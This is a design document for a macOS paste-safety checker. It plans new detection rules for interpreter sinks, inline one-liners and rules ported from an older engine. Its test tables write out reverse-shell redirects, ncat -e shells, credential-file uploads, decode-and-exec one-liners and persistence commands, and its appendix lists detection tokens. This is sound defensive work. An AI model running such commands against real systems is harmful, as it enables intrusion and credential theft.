# Yopo detection gaps: code sinks, a look inside one-liners, and the rules not carried over

Status: design, approved by the maintainer · 2026-12-24

Applies to the Rust macOS app in `rust/yopo` (v0.5.1). The plan that implements it is `docs/plans/2026-12-24-yopo-detection-gaps-plan.md`.

## Intent

Yopo tells someone whether text they are about to paste into Terminal carries warning signs. Today several common lure shapes get no clear answer, for three reasons:

1. **Only shells count as a place where code runs.** `curl … | python3`, `curl … | osascript` and `bash <(curl …)` are described as plain downloads. `eval "$(… | base64 -d)"` gets no finding at all.
2. **Yopo does not read code handed to an interpreter.** `python3 -c "…urlopen…exec…"` and `perl -e 'system("curl … | sh")'` come back "Inconclusive".
3. **Rules the TypeScript engine had were not carried over.** `dscl . -authonly`, `tccutil reset`, `eth_call` and others have no rule in Rust.

"Inconclusive" matters because the Clipboard Monitor stays silent on it. A person who copies one of these commands gets no warning.

This change closes those three gaps without making Yopo louder on ordinary commands.

## Terms

- **Sink:** a command that runs the text it is given as code.
- **Levels:** every finding has a level. *Note* is 0, *Suspicious* is 10, *High risk* is 11.
- **Verdict:** the highest level present. When the only level-10 findings are `partial` ("Some of the text is dynamic, invalid or unsupported") or `url-unchecked`, the verdict is **Inconclusive**.
- **Exit code:** 0, 10 or 11. Suspicious and Inconclusive both exit 10.
- **Monitor:** the opt-in Clipboard Monitor. It alerts on Suspicious and High risk only. It analyzes a line only when the line looks like a command: it contains `|`, `;`, `&`, a backtick or `$(`, its first word contains `=`, or its first word is on a fixed list (`language()` in `monitor.rs`).
- **Static text:** text the shell passes unchanged. Single-quoted text, or double-quoted or bare text with no `$` expansion and no backticks.
- **Floor:** everyday lines that must not get louder than they are today.

## Goals

1. A download or a decoding step that feeds any sink gets the verdict it gets today when it feeds `sh`.
2. Static one-liner code for Python, Perl, Ruby, Node, PHP and JavaScript `osascript` gets a bounded lexical check for shell-outs and for fetch-and-execute or decode-and-execute patterns.
3. The rules not carried over exist again as syntax-tree rules, with a few close relatives (reverse shells, uploads, credential files, more persistence paths).
4. The monitor analyzes lines that start with the newly covered commands.
5. The floor holds: nothing that is silent in the monitor today starts alerting, unless section 6 lists it.

## Non-goals

- Linking separate statements into chains (download, then `chmod +x`, then run).
- Lure text and destination signals (comment lures, lookalike hosts, raw IP addresses).
- AppleScript whose `do shell script` argument is only partly literal. Shell rules reach a script only when the whole argument is literal, and that stays so. The cost is real: stealer scripts usually build `dscl . -authonly` from variables, so `password-validation` will not fire on them in AppleScript mode. That needs AppleScript work of its own.
- A real parser for any language other than Bash.
- Changes to the monitor's alert categories, popup text or native code.
- Changes to the installer action preview (its rows, headings and comparison keys) or to the reference catalog. The new findings do apply to inspected installers, because inspection runs the same scanner.
- A release or version bump.

## Anti-goals

These would make the change a failure even if it works:

- The monitor starts alerting on ordinary developer one-liners, and people learn to dismiss it.
- Any finding sentence contains text taken from the sample.
- A sentence reads as proof of what the command does. Findings are lexical evidence, written in the existing register: "requests", "references", "names", "resembles", "appears to".
- Code Yopo does not parse is shown with complete coverage.
- An existing verdict gets lower.

## Constraints

These already hold in the codebase and must keep holding.

- **No execution, no network.** The scanner starts no process and opens no connection. `tests/hygiene.rs` scans the source for calls that would.
- **Fixed text only.** Each finding sentence is a constant listed in `wire::MESSAGES`; each derived-layer name is listed in `LAYERS`. The app rejects any other text from the helper.
- **The table guard has a blind spot.** `tests/wire.rs` checks only string literals inside `.add(` calls in `lib.rs`, `applescript.rs` and `explain.rs`. Sentences that come from a new module or from a table would escape it, so the guard must be extended to wherever the new sentences live.
- **Parsing stays in the helper.** All new scanning runs inside the existing analysis (`analyze_local`), in safe Rust. No new dependency and no new C code.
- **Existing limits apply:** 256 KiB of input, three nested levels, 256 KiB of cumulative expansion, a two-second deadline, 64 findings, 32 layers.
- **The evasion promise.** `tests/evasion.rs` requires that text Yopo cannot follow never gets the clean verdict and that wrapping a High risk command does not lower it. `KNOWN_GAPS` stays empty.
- **Monitor and window agree.** `tests/monitor.rs` checks every row of `fixtures/command-check/cases.tsv` against the monitor's classification.

Two rules follow for this change: **no verdict is lowered**, and **nothing that is `partial` today becomes complete**. New findings sit beside `partial`; they do not replace it.

## Approaches

The open question was how far Yopo looks into code handed to an interpreter.

- **A. Same rules for every sink.** Interpreters, `eval`, `source` and `<(…)` get the verdict the same command gets with `| sh`. Smallest. It leaves `python3 -c "…"` and `perl -e '…'` Inconclusive, because the payload sits in text Yopo does not read.
- **B. A, plus a bounded look inside static one-liners.** Shell-out strings are checked as shell text, and fixed token lists flag fetch-and-execute and decode-and-execute. It closes the one-liner rows at the cost of token lists to maintain and some false-positive risk.
- **C. A real parser per language.** Dropped: three or four more C grammars in the helper, each with its own fuzz target and license notice, for the sake of one-liners.
- **D. Flag every inline one-liner as Suspicious.** Dropped: Homebrew's own installer runs `ruby -e "require 'erb'"` and tells people to paste `eval "$(/opt/homebrew/bin/brew shellenv)"`. The monitor would alert on both.

**Chosen: B** (the maintainer, 2026-12-24), built as A first and the look inside second, so A lands even if B's lists need tuning.

## Design

### 1. Sinks

The sink set:

- **Shells (today):** `sh`, `bash`, `zsh`, `dash`, `ksh`.
- **Interpreters (new):** `python` (including `python2`, `python3` and versioned names such as `python3.12`), `perl`, `ruby`, `node`, `php`, `osascript`.
- **Shell built-ins that run text (new):** `eval`, `source`, `.`.

`shell()` keeps its meaning, because it decides when `-c` text is parsed with the Bash grammar. Sinks get a separate test.

A sink can receive code in four ways:

| Form | Example | Treated like |
|---|---|---|
| A pipe into a sink that reads its program from standard input | `curl U \| python3` | `curl U \| sh` |
| A command substitution as the code argument | `eval "$(X)"`, `python3 -c "$(X)"`, `osascript -e "$(X)"` | `sh -c "$(X)"` |
| A process substitution as the script | `bash <(X)`, `source <(X)` | `sh -c "$(X)"` |
| Static text | `eval 'text'` | `sh -c 'text'` |

"Treated like" covers downloads and decoders only. When the upstream step is `curl`, `wget`, `git clone` or a decoder, it gets the findings it gets today when it feeds a shell: `download-run-unlisted`, `download-run-insecure`, `download-run-obfuscated`, `remote-shell`, `decode-run`.

Details the builder cannot guess:

- **`pipe-shell` is not extended.** Today `cat file | bash` is Suspicious because a shell receives another command's output. `cat x.rb | ruby`, `echo 'print(1)' | python3` and `pbpaste | python3` stay as they are. Extending the rule would alert on every pipe into an interpreter, which is approach D by another route. These pipes gain the `inline-code` Note below, and `echo 'static text' | python3` gets the look inside from section 2.
- **Data or code on standard input.** An interpreter is a sink for a pipe only when it would read its program from standard input: it has no program option (`-c`, `-e`, `-m`, `-r`, `--eval`, `--print` and the like) and no script argument other than `-` or `/dev/stdin`. `curl U | python3 -m json.tool` and `curl U | perl -pe '…'` pass data and keep today's findings. Options alone do not stop an interpreter reading standard input. When Yopo cannot tell whether a word is an option's value or a script, it keeps `partial` and does not raise.
- **Listed sources.** The allowance for Homebrew, rustup and nvm (`download-listed`, a Note) applies only when the sink is a shell, since those are shell scripts. Into any other interpreter a listed address is treated as unlisted.
- **Wording.** The existing sentences say "to a shell". Interpreter cases need variants that say "to an interpreter", under the same ids, so report categories and the monitor's "may run downloaded code" alert keep working. `eval` and `source` are the shell, so the existing wording fits them.
- **Wrappers.** `curl U | sudo python3` resolves the sink behind the wrapper, as it does today for shells.
- **Static `eval`.** The arguments are joined and analyzed as a nested Bash layer under the existing layer name "Text passed to the shell". `eval` still adds `partial`.
- **A sink with no download or decoder upstream** keeps today's verdict and gains a Note:

| id | Level | Trigger | Sentence |
|---|---|---|---|
| `dynamic-shell` | Note | `eval` with text that is not static; `source` or `.` with a file | "The command asks the shell to run text that exists only at run time (eval or source). Yopo cannot see that text." |
| `inline-code` | Note | An interpreter with a `-c` / `-e` style code argument, or one that reads its program from a pipe | "The command passes code to an interpreter. Yopo does not parse this language." |

### 2. A look inside static one-liners

This applies to interpreter code that is static text, in two places:

- the code argument of `python -c`, `perl -e` / `-E`, `ruby -e`, `node -e` / `-p` / `--eval` / `--print`, `php -r` and `osascript -l JavaScript -e`
- the single static argument of `echo` or `printf` piped straight into an interpreter that reads its program from standard input

The existing `literal()` helper is too strict for this: for double-quoted and bare text it rejects brackets, braces and inner quotes, which code is full of. The builder needs a static-string resolver based on the syntax tree, with the shell's own double-quote escapes resolved.

When the code is not static, there is no look inside. The `inline-code` Note and `partial` stand.

**Check 1: shell-out strings.** Each language has a fixed list of calls that hand a string to a shell (starting lists in the appendix). When the first argument of such a call is one plain string literal in that language, with no interpolation or concatenation, the string is analyzed as shell text in a new derived layer named "Shell text in inline code". Its findings count like those of any nested layer.

**Check 2: fetch, decode and execute tokens.** Each language has three fixed token lists:

- **fetch:** network access
- **decode:** Base64, hex, compression or character-code decoding
- **execute:** running text as code. Every shell-out call from check 1 counts, whether or not its argument could be read.

| id | Level | Trigger | Sentence |
|---|---|---|---|
| `inline-fetch-run` | Suspicious | A fetch token and an execute token in the same code | "Inline code appears to fetch remote content and execute it. Yopo does not parse this language." |
| `inline-decode-run` | High risk | A decode token inside the parentheses of an execute call, as in `exec(base64.b64decode(…))` or `eval(atob(…))` | "Inline code appears to decode text and execute it. Yopo does not parse this language." |
| `inline-decode-run` | Suspicious | A decode token and an execute token in the same code, not nested | same sentence |

One class alone raises nothing. The levels mirror the shell: `curl U | sh` from an unlisted source is Suspicious today, and `… | base64 -d | sh` is High risk. High risk needs the nesting because two tokens in the same line are weak evidence, and High risk tells the person to contact their security team.

**Tokens must be callable or qualified forms**, never a bare word that is also an ordinary method name: `exec(` not preceded by `.`, `os.system(`, `child_process`. Three near-misses are mandatory tests and must raise nothing:

- Python `re.compile(…)` beside `b64decode(…)`
- JavaScript `pattern.exec(…)` beside `atob(…)`
- JavaScript `.toString('hex')` beside `eval(…)`

The check is lexical. An author who splits or builds the token strings is not caught; that input stays Inconclusive, as it is today. The README must say so.

`osascript -e` without `-l JavaScript` keeps the existing AppleScript reconstruction.

### 3. Rules

Each rule is a match on the parsed command, like the existing ones. Each works behind wrappers (`sudo`, `env` and the rest) and inside nested layers, which includes fully literal AppleScript shell arguments and shell text found by check 1.

| id | Level | Trigger | Sentence |
|---|---|---|---|
| `password-validation` | High risk | `dscl` with an `-authonly` or `authonly` argument | "The command requests a password check against the local account directory." |
| `reverse-shell` | High risk; Suspicious for a bare port check | A redirect to or from `/dev/tcp/…` or `/dev/udp/…`; `nc`, `netcat` or `ncat` with `-e`; `ncat` with `--exec`, `-c` or `--sh-exec` | "The command requests a connection that can attach a shell or program to a network address." |
| `upload-sensitive` | High risk | A `curl` or `wget` upload option whose source is a credential path (the `credential-files` list plus the existing browser and wallet lists), or standard input fed directly by a sensitive producer | "The command names a credential or key store as data to send to a network address." |
| `upload` | Suspicious | Any other `curl` or `wget` upload option to an unlisted address, when the response is not run. Replaces `download-unlisted` for that command. | "The command requests sending data to an unfamiliar destination." |
| `privacy-permissions` | Suspicious | `tccutil` with `reset`; a file argument ending in `/TCC.db` on the file-reading commands | "The command requests a reset of macOS privacy permissions (TCC) or references their database." |
| `credential-files` | Suspicious | A file argument matching the list below, on the commands that already get the browser and wallet check | "A file argument resembles a credential or key store. Access is unconfirmed." |
| `launch-path` (existing) | Suspicious | New triggers: a `tee` path argument, or a `>` / `>>` redirect destination, containing `/LaunchAgents/` or `/LaunchDaemons/` | existing sentence |
| `scheduled-task` | Suspicious | `crontab` with a file argument or `-`. Not `-l`, `-r` or `-e` alone. | "The command requests installation of scheduled tasks (crontab)." |
| `blockchain-lookup` | Suspicious | The token `eth_call` inside a `curl` or `wget` argument | "A request references a smart-contract call (eth_call). Check why the command needs it." |
| `startup-file` | Note | A `>` / `>>` redirect destination or `tee` path whose file name is `.zshrc`, `.zprofile`, `.zshenv`, `.bashrc`, `.bash_profile` or `.profile` | "The command references a shell startup file as a write destination." |
| `host-profile` | Note | `system_profiler`; `ioreg` | "The command requests details that identify this Mac." |
| `background` | Note | `nohup` together with a trailing `&` | "The command requests that a program keep running after the terminal closes." |

**The `credential-files` list:** `/.ssh/id_*` unless it ends in `.pub`; `/.aws/credentials`; credential files under `/.config/gcloud/`; `/.kube/config`; `/.netrc`; `/.gnupg/private-keys-v1.d` and `secring.gpg`; files ending in `.keychain-db` or `.keychain` under a `Keychains` folder.

**Partly static paths.** Path rules match the static part of a word after its surrounding quotes are removed. A variable elsewhere in the word does not stop a match, so `"$HOME/Library/LaunchAgents/a.plist"`, `"$HOME/.ssh/id_rsa"` and `/dev/tcp/$IP/$PORT` all match. This follows the existing `launch-path` rule, which already matches by substring. The existing browser and wallet checks get the same quote handling; today they miss `cat "$HOME/…/Login Data"` because the closing quote is still attached.

**Redirects.** Today no verdict rule reads a redirect's destination; only the installer preview does. `reverse-shell`, `launch-path` and `startup-file` read it under the rule above. `partial` stays.

**Port checks.** A redirect to or from a socket path is a bare port check, and Suspicious, only when all of these hold. It is the only redirect in the statement that targets a socket, and it is a plain `<` or `>` on the default descriptor. Every other redirect in the statement goes to `/dev/null`. The statement has no command, or its command is `echo`, `printf`, `:` or `true`, written as a bare name with no folder in front, with only literal arguments, and it has no variable assignment. `printf` has the format alone: exactly one argument that, with quotes removed, does not start with `-`, or exactly two arguments of which the first is `--`. No node of the statement in the syntax tree has more than 32 children. The statement is not a stage of a pipeline. The redirect is attached to a command or is a statement of its own; it is not attached to a function definition. A statement with no command is not directly inside a command or process substitution, and it stands in the text as given or in the code argument of a shell (`bash -c '…'`), not in text for `eval` or in any other derived layer. Earlier in the text, no function definition that the parser recognizes and no `alias` command whose arguments the scan reads defines one of the four names. The socket path may hold variables but not a command substitution. Every other redirect to or from a socket path is High risk.

**Lists.** The rules keep their own path lists, built on the existing `sensitive` and `startup_file` helpers in `actions.rs` without widening them. Widening those helpers would add rows to the installer preview and change its comparison keys, which is a non-goal.

`host-profile` and `background` are the first to cut if the change grows.

### 4. Clipboard Monitor

- `language()` in `monitor.rs` learns the first words that are now covered: the interpreters, `eval`, `source`, `.`, `dscl`, `tccutil`, `crontab`, `nc`, `ncat`, `netcat`, `tee`, `sqlite3`, `system_profiler`, `ioreg`. Today a line such as `tccutil reset All` or `dscl . -authonly u p` has no first word on the list and no `|` or `;`, so the monitor skips it.
- One side effect: `sqlite3 …/Cookies .dump` is already Suspicious in the window, but the monitor skips it today. With `sqlite3` on the list it starts alerting.
- Alert categories, popup text and native code do not change. New Suspicious and High risk findings arrive as "A copied shell command may be unsafe." Interpreter variants of `download-run-insecure` and `download-run-obfuscated` arrive as "A copied command may run downloaded code."

### 5. Reports and docs

- Each new sentence is added to `wire::MESSAGES`, and the new layer name to `LAYERS`.
- `category()` in `report.rs` gets an entry for each new id.
- The JSON report stays schema version 1. New `id` and `category` values are additions.
- `rust/yopo/README.md` is updated in "Understand the findings" and "Limits". `SECURITY.md` does not change: no boundary moves.

### 6. What changes for people

Every "today" value was measured on a local 0.5.1 build through `--stdin`. The monitor column follows from its source; the monitor itself was not run.

**Exit code rises from 10 to 11:**

| Input | Today | After |
|---|---|---|
| `curl -k U \| python3`, `curl http://… \| python3` | Suspicious | High risk |
| `bash <(curl -k U)`, `source <(curl http://…)` | Suspicious | High risk |
| `eval "$(echo B64 \| base64 -d)"` | Inconclusive | High risk |
| `dscl . -authonly user pass` | Inconclusive | High risk |
| `bash -i >& /dev/tcp/192.0.2.1/4444 0>&1`, the same with `$IP/$PORT`, `ncat -e /bin/sh 192.0.2.1 4444` | Inconclusive | High risk |
| `curl -F f=@/Users/a/.ssh/id_rsa U` | Suspicious | High risk |
| `python3 -c "import base64;exec(base64.b64decode('…'))"` | Inconclusive | High risk |

**Exit code rises from 0 to 10:**

| Input | Today | After |
|---|---|---|
| `cat ~/.ssh/id_rsa`, `cat ~/.aws/credentials` | No warning signs found | Suspicious |

**Exit code stays 10; the label changes from Inconclusive to Suspicious, so the monitor starts alerting:**

- `python3 -c "…urlopen…exec…"` and other fetch-and-execute one-liners
- `perl -e 'system("curl -s U\|sh")'` and `python3 -c "import os; os.system('curl -s U \| sh')"` (through check 1)
- `tccutil reset All`; `sqlite3 …/TCC.db .dump`
- `echo x | sudo tee /Library/LaunchDaemons/a.plist`; `echo x > ~/Library/LaunchAgents/a.plist`, also with `"$HOME/…"`
- `crontab -`; `crontab /tmp/jobs`
- `cat "$HOME/.ssh/id_rsa"`; `cat "$HOME/…/Login Data"`

**The monitor starts alerting with no change in the window:** `sqlite3 …/Cookies .dump`.

**Same level, better reason:** `curl U | python3`, `curl U | osascript`, `bash <(curl U)` and `source <(curl U)` stay Suspicious but say the download is linked to a sink. `curl -d '{"a":1}' U` stays Suspicious as `upload`.

**The floor. These must stay exactly as loud as today:**

| Input | Today and after |
|---|---|
| `eval "$(/opt/homebrew/bin/brew shellenv)"` | Inconclusive |
| `echo 'eval "$(/opt/homebrew/bin/brew shellenv)"' >> ~/.zprofile` | Inconclusive |
| `. "$HOME/.cargo/env"`; `source ~/.zshrc` | Inconclusive |
| `python3 -c 'print(1)'`; `ruby -e "require 'erb'"` | Inconclusive |
| `node -e "require('child_process').execSync('ls')"` | Inconclusive |
| `echo 'print(1)' \| python3`; `cat x.rb \| ruby` | Inconclusive |
| `pbcopy < ~/.ssh/id_ed25519.pub`; `crontab -l`; `ssh-add ~/.ssh/id_ed25519`; `nc -c mail.invalid 25` | Inconclusive |
| `cat ~/.ssh/id_ed25519.pub` | No warning signs found |
| `curl -s U \| python3 -m json.tool`; `curl -s U \| python3 -c 'import json,sys; …'`; `curl -s U \| perl -pe 's/a/b/'` | Suspicious, as a plain download |
| `bash -c 'echo hello'`; `nohup sh -c 'ls' &` | No warning signs found |

On this Mac `nc -c` means "send CRLF line endings", which is why it is on the floor and not a trigger.

**Inspected installers.** The three reviewed installers (Homebrew HEAD, nvm v0.42.0, rustup) read as Suspicious when fed as plain text, and none may rise. A text search of the three snapshots found nothing a new High risk trigger would match. The snapshots sit in a local review bundle outside the repository (`rust/yopo/references/review/2026-12-16` in the `codex/installer-supply-chain` worktree).

## Acceptance

- Every row in section 6 is a test. The rising rows go in `fixtures/command-check/cases.tsv` with their id and line. The floor rows go in a fixture that asserts the verdict label, and a silent monitor wherever the label is Inconclusive or clean.
- Every existing row of `cases.tsv` keeps its exit code.
- `tests/evasion.rs` passes with `KNOWN_GAPS` empty. The generator that puts a wrapper in front of a piped shell also covers the new sinks (`| sudo python3`).
- Each token in the final lists has a test that it triggers. The three mandatory near-misses raise nothing.
- `do shell script "dscl . -authonly u p"` in AppleScript mode reports `password-validation`.
- The table guard in `tests/wire.rs` covers every place a new sentence is emitted.
- No finding sentence, report or export contains sample text (the existing privacy tests, extended to the new findings).
- `cargo fmt --check`, `cargo clippy --locked --all-targets -- -D warnings`, `cargo test --locked` and `sh build-local.sh` pass. The last one proves a new High risk sample returns 11 through the sandboxed helper.
- **Local, manual step:** the three installer snapshots give the same verdict line before and after, both as plain text through `--stdin` and in installer mode (`check_installer`, which is what inspection runs). The review bundle is outside the repository, so CI cannot run this.

## Left to the builder

- Per-interpreter option tables (which options take a value, which mean "program follows").
- The exact token lists, starting from the appendix. Entries may be added or removed with a test each. The three classes, the callable-form rule, the nesting rule and the levels are fixed.
- Sentence polish, within the fixed-text rule and the existing register.
- Category names for the new ids.
- Module layout and how redirects are read from the syntax tree.
- Whether literal addresses inside inline code are recorded as defanged indicators.
- Order of work, as long as section 1 lands before section 2.

## Calls I made, for review

These were not discussed in detail. Each is easy to change now.

1. The level of every rule in section 3.
2. `cat ~/.ssh/id_rsa` and `cat ~/.aws/credentials` go from clean to Suspicious. `.npmrc`, Docker and Git credential files are left off the list.
3. `pipe-shell` is not extended to interpreters, so `cat x.rb | ruby` stays Inconclusive.
4. Inline decode-and-execute is High risk only when the decode sits inside the execute call; side by side it is Suspicious. A fetch token alone, or an execute token alone, raises nothing.
5. Path rules match through `$HOME` and other variables, and the existing browser and wallet checks get the same fix.
6. `nc -e` is a trigger; `nc -c` is not.
7. The listed-source allowance applies only to shells.
8. `eval`, `source` and every interpreter always keep `partial` in this round.
9. The installer preview's own lists are left alone; the new rules keep separate lists.
10. New ids for new concepts; existing ids with new sentence variants for sink parity. JSON schema version stays 1.
11. `host-profile` and `background` are cut first if the change grows.
12. Decoded Base64 on its way into a non-shell interpreter is shown as a preview layer only; `decode-run` already makes it High risk.

## Appendix: starting token lists

All entries are callable or qualified forms. A bare name such as `exec(` or `eval(` matches only when it is not preceded by `.`.

| Language | Shell-out calls (check 1, also *execute*) | Other *execute* | *fetch* | *decode* |
|---|---|---|---|---|
| Python | `os.system(`, `os.popen(`, `subprocess.run(`, `subprocess.call(`, `subprocess.Popen(`, `subprocess.check_output(`, `subprocess.check_call(`, `subprocess.getoutput(` | `exec(`, `eval(` | `urlopen(`, `urlretrieve(`, `requests.get(`, `requests.post(`, `http.client.`, `socket.socket(`, `socket.create_connection(` | `b64decode(`, `a2b_base64(`, `bytes.fromhex(`, `unhexlify(`, `zlib.decompress(`, `codecs.decode(` |
| Perl | `system(`, `exec(`, backticks, `qx(` and `qx{` | `eval ` followed by a string or variable, not a block | `LWP::`, `HTTP::Tiny`, `IO::Socket` | `decode_base64(` |
| Ruby | `system(`, `exec(`, backticks, `%x(`, `IO.popen(`, `Open3.` | `eval(`, `instance_eval(` | `Net::HTTP`, `URI.open(`, `TCPSocket` | `decode64(` |
| Node and JavaScript `osascript` | `execSync(`, `spawnSync(`, `child_process`, `doShellScript(` | `eval(`, `new Function(`, `vm.runIn` | `fetch(`, `http.get(`, `https.get(`, `XMLHttpRequest`, `net.connect(`, `NSURL` | `atob(`, `fromCharCode(` |
| PHP | `system(`, `exec(`, `shell_exec(`, `passthru(`, `popen(`, `proc_open(`, backticks | `eval(` | `file_get_contents(` with an `http` address, `curl_exec(`, `fsockopen(` | `base64_decode(`, `gzinflate(`, `str_rot13(`, `hex2bin(` |
